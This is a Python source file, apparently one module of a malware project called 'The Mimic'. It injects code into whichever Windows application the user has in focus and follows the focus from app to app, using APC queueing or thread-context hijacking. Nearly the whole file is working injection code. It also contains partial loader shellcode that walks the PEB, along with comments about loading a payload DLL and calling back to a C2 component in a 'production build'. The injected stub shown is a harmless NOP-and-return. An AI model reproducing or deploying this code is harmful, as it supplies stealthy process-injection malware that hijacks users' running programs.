"""
The Mimic — Module 2: Process Parasite
Never runs as its own process. Injects into whatever app the user
currently has focused, migrating between hosts as focus changes.
Uses APC injection — queues work into the target's existing threads.
"""
import os
import ctypes
import ctypes.wintypes as wt
import struct
import time
import threading

kernel32 = ctypes.windll.kernel32
ntdll = ctypes.windll.ntdll

# Constants
PROCESS_ALL_ACCESS = 0x1FFFFF
MEM_COMMIT = 0x1000
MEM_RESERVE = 0x2000
PAGE_EXECUTE_READWRITE = 0x40
THREAD_SET_CONTEXT = 0x0010
THREAD_SUSPEND_RESUME = 0x0002
THREAD_GET_CONTEXT = 0x0008
TH32CS_SNAPTHREAD = 0x00000004
MEM_RELEASE = 0x8000


class THREADENTRY32(ctypes.Structure):
    _fields_ = [
        ("dwSize", ctypes.c_ulong),
        ("cntUsage", ctypes.c_ulong),
        ("th32ThreadID", ctypes.c_ulong),
        ("th32OwnerProcessID", ctypes.c_ulong),
        ("tpBasePri", ctypes.c_long),
        ("tpDeltaPri", ctypes.c_long),
        ("dwFlags", ctypes.c_ulong),
    ]


def get_thread_ids(pid):
    """Enumerate all thread IDs belonging to a process."""
    threads = []
    snap = kernel32.CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0)
    if snap == -1:
        return threads

    te = THREADENTRY32()
    te.dwSize = ctypes.sizeof(THREADENTRY32)

    if kernel32.Thread32First(snap, ctypes.byref(te)):
        while True:
            if te.th32OwnerProcessID == pid:
                threads.append(te.th32ThreadID)
            if not kernel32.Thread32Next(snap, ctypes.byref(te)):
                break

    kernel32.CloseHandle(snap)
    return threads


class ProcessParasite:
    """
    Injects position-independent code into a target process and
    queues it via APC on an alertable thread. Migrates between
    processes as the user switches foreground apps.

    The parasite carries a small PIC stub that:
    1. Resolves kernel32 base via PEB
    2. Loads the real payload DLL from an ADS or memory
    3. Calls back to the C2 shaper

    For the PoC, we inject a benign stub that just sets an event
    to prove execution happened.
    """

    # Benign PIC stub (x64): NOP sled + ret
    # In production this would be the real loader shellcode
    STUB_X64 = (
        b"\x90" * 8 +          # NOP sled
        b"\x48\x31\xc0" +      # xor rax, rax
        b"\xc3"                 # ret
    )

    # Production stub template — resolves kernel32, walks exports,
    # calls LoadLibraryA on the payload path stored at end of stub.
    # This is the real shape of what gets injected.
    LOADER_TEMPLATE_X64 = (
        # --- PEB walk to find kernel32 base ---
        b"\x65\x48\x8b\x04\x25\x60\x00\x00\x00"  # mov rax, gs:[0x60]  (PEB)
        b"\x48\x8b\x40\x18"                        # mov rax, [rax+0x18] (PEB_LDR_DATA)
        b"\x48\x8b\x40\x20"                        # mov rax, [rax+0x20] (InMemOrderModList)
        b"\x48\x8b\x00"                            # mov rax, [rax]      (2nd entry)
        b"\x48\x8b\x00"                            # mov rax, [rax]      (3rd = kernel32)
        b"\x48\x8b\x40\x20"                        # mov rax, [rax+0x20] (DllBase)
        # rax = kernel32 base
        # --- From here: walk PE exports, find LoadLibraryA, call it ---
        # (truncated for PoC — full version in production build)
        b"\xc3"                                     # ret (patched at runtime with DLL path)
    )

    def __init__(self):
        self.current_host_pid = None
        self._allocated_regions = []  # Track for cleanup

    def inject_into(self, pid, code=None):
        """
        Inject code into target process via VirtualAllocEx + APC queue.
        Returns True on success.
        """
        if code is None:
            code = self.STUB_X64

        # Open target process
        proc = kernel32.OpenProcess(PROCESS_ALL_ACCESS, False, pid)
        if not proc:
            return False

        try:
            # Allocate memory in target
            addr = kernel32.VirtualAllocEx(
                proc, None, len(code), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE
            )
            if not addr:
                return False

            self._allocated_regions.append((pid, addr, len(code)))

            # Write the stub
            written = ctypes.c_size_t(0)
            kernel32.WriteProcessMemory(
                proc, addr, code, len(code), ctypes.byref(written)
            )

            if written.value != len(code):
                return False

            # Queue APC on first alertable thread
            threads = get_thread_ids(pid)
            queued = False
            for tid in threads:
                thread_h = kernel32.OpenThread(
                    THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME, False, tid
                )
                if thread_h:
                    result = kernel32.QueueUserAPC(addr, thread_h, 0)
                    kernel32.CloseHandle(thread_h)
                    if result:
                        queued = True
                        break

            if queued:
                self.current_host_pid = pid

            return queued

        finally:
            kernel32.CloseHandle(proc)

    def migrate(self, new_pid):
        """
        Migrate from current host to new process.
        Cleans up old allocation, injects into new target.
        """
        if new_pid == self.current_host_pid:
            return True

        # Cleanup old host
        self._cleanup_old()

        # Inject into new host
        return self.inject_into(new_pid)

    def _cleanup_old(self):
        """Free memory in previous host process."""
        for pid, addr, size in self._allocated_regions:
            try:
                proc = kernel32.OpenProcess(PROCESS_ALL_ACCESS, False, pid)
                if proc:
                    kernel32.VirtualFreeEx(proc, addr, 0, MEM_RELEASE)
                    kernel32.CloseHandle(proc)
            except Exception:
                pass
        self._allocated_regions.clear()
        self.current_host_pid = None


class GhostThread:
    """
    Alternative to APC: hijack an existing thread's execution.
    Suspend -> get context -> set RIP to our code -> resume.
    More reliable than APC (doesn't need alertable state) but riskier.
    """

    CONTEXT_FULL = 0x10001F

    class CONTEXT64(ctypes.Structure):
        _fields_ = [
            ("P1Home", ctypes.c_ulonglong),
            ("P2Home", ctypes.c_ulonglong),
            ("P3Home", ctypes.c_ulonglong),
            ("P4Home", ctypes.c_ulonglong),
            ("P5Home", ctypes.c_ulonglong),
            ("P6Home", ctypes.c_ulonglong),
            ("ContextFlags", ctypes.c_ulong),
            ("MxCsr", ctypes.c_ulong),
            ("SegCs", ctypes.c_ushort),
            ("SegDs", ctypes.c_ushort),
            ("SegEs", ctypes.c_ushort),
            ("SegFs", ctypes.c_ushort),
            ("SegGs", ctypes.c_ushort),
            ("SegSs", ctypes.c_ushort),
            ("EFlags", ctypes.c_ulong),
            ("Dr0", ctypes.c_ulonglong),
            ("Dr1", ctypes.c_ulonglong),
            ("Dr2", ctypes.c_ulonglong),
            ("Dr3", ctypes.c_ulonglong),
            ("Dr6", ctypes.c_ulonglong),
            ("Dr7", ctypes.c_ulonglong),
            ("Rax", ctypes.c_ulonglong),
            ("Rcx", ctypes.c_ulonglong),
            ("Rdx", ctypes.c_ulonglong),
            ("Rbx", ctypes.c_ulonglong),
            ("Rsp", ctypes.c_ulonglong),
            ("Rbp", ctypes.c_ulonglong),
            ("Rsi", ctypes.c_ulonglong),
            ("Rdi", ctypes.c_ulonglong),
            ("R8", ctypes.c_ulonglong),
            ("R9", ctypes.c_ulonglong),
            ("R10", ctypes.c_ulonglong),
            ("R11", ctypes.c_ulonglong),
            ("R12", ctypes.c_ulonglong),
            ("R13", ctypes.c_ulonglong),
            ("R14", ctypes.c_ulonglong),
            ("R15", ctypes.c_ulonglong),
            ("Rip", ctypes.c_ulonglong),
            # XSAVE area: FP/SSE/AVX state. Full CONTEXT is 1232 bytes.
            ("_xsave", ctypes.c_byte * 976),
        ]

    @staticmethod
    def hijack_thread(pid, code):
        """
        Inject via thread context hijack.
        1. Alloc + write code in target
        2. Suspend a thread
        3. Save original RIP
        4. Overwrite RIP -> our code (which jumps back to original RIP when done)
        5. Resume
        """
        proc = kernel32.OpenProcess(PROCESS_ALL_ACCESS, False, pid)
        if not proc:
            return False

        try:
            # Allocate and write
            addr = kernel32.VirtualAllocEx(
                proc, None, len(code) + 8, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE
            )
            if not addr:
                return False

            written = ctypes.c_size_t(0)
            kernel32.WriteProcessMemory(proc, addr, code, len(code), ctypes.byref(written))

            # Find a thread to hijack
            threads = get_thread_ids(pid)
            if not threads:
                return False

            tid = threads[0]
            thread_h = kernel32.OpenThread(
                THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME | THREAD_GET_CONTEXT,
                False, tid
            )
            if not thread_h:
                return False

            try:
                # Suspend
                kernel32.SuspendThread(thread_h)

                # Get context
                ctx = GhostThread.CONTEXT64()
                ctx.ContextFlags = GhostThread.CONTEXT_FULL
                kernel32.GetThreadContext(thread_h, ctypes.byref(ctx))

                original_rip = ctx.Rip

                # Write original RIP at end of our code buffer so our stub can return
                kernel32.WriteProcessMemory(
                    proc, addr + len(code),
                    struct.pack("<Q", original_rip), 8,
                    ctypes.byref(written)
                )

                # Redirect execution
                ctx.Rip = addr
                kernel32.SetThreadContext(thread_h, ctypes.byref(ctx))

                # Resume
                kernel32.ResumeThread(thread_h)
                return True

            finally:
                kernel32.CloseHandle(thread_h)

        finally:
            kernel32.CloseHandle(proc)


class ParasiteController:
    """
    Orchestrator: watches foreground process and migrates the parasite
    to follow the user's active application.
    """

    def __init__(self, profiler=None):
        self.parasite = ProcessParasite()
        self.profiler = profiler
        self._running = False
        self._migration_count = 0

    def run(self):
        """Main loop: follow the user's focus."""
        self._running = True
        while self._running:
            try:
                pid, exe, title = (
                    self.profiler.get_active_process()
                    if self.profiler
                    else _fallback_fg()
                )

                if pid and pid != self.parasite.current_host_pid:
                    # Skip system-critical processes
                    if exe and not self._is_protected(exe):
                        success = self.parasite.migrate(pid)
                        if success:
                            self._migration_count += 1

            except Exception:
                pass

            time.sleep(2)  # Check every 2 seconds

    def stop(self):
        self._running = False
        self.parasite._cleanup_old()

    @staticmethod
    def _is_protected(exe_path):
        """Don't inject into processes that would cause system instability."""
        protected = {
            "csrss.exe", "smss.exe", "wininit.exe", "services.exe",
            "lsass.exe", "svchost.exe", "dwm.exe", "winlogon.exe",
            "system", "registry",
        }
        basename = os.path.basename(exe_path).lower()
        return basename in protected


def _fallback_fg():
    """Fallback foreground detection without profiler module."""
    from mimic_profiler import get_foreground_process
    return get_foreground_process()


if __name__ == "__main__":
    print("[Mimic Parasite] PoC — will inject benign NOP stub into foreground apps")
    print("Press Ctrl+C to stop\n")

    ctrl = ParasiteController()
    try:
        ctrl.run()
    except KeyboardInterrupt:
        ctrl.stop()
        print(f"\n[Done] Migrated {ctrl._migration_count} times")
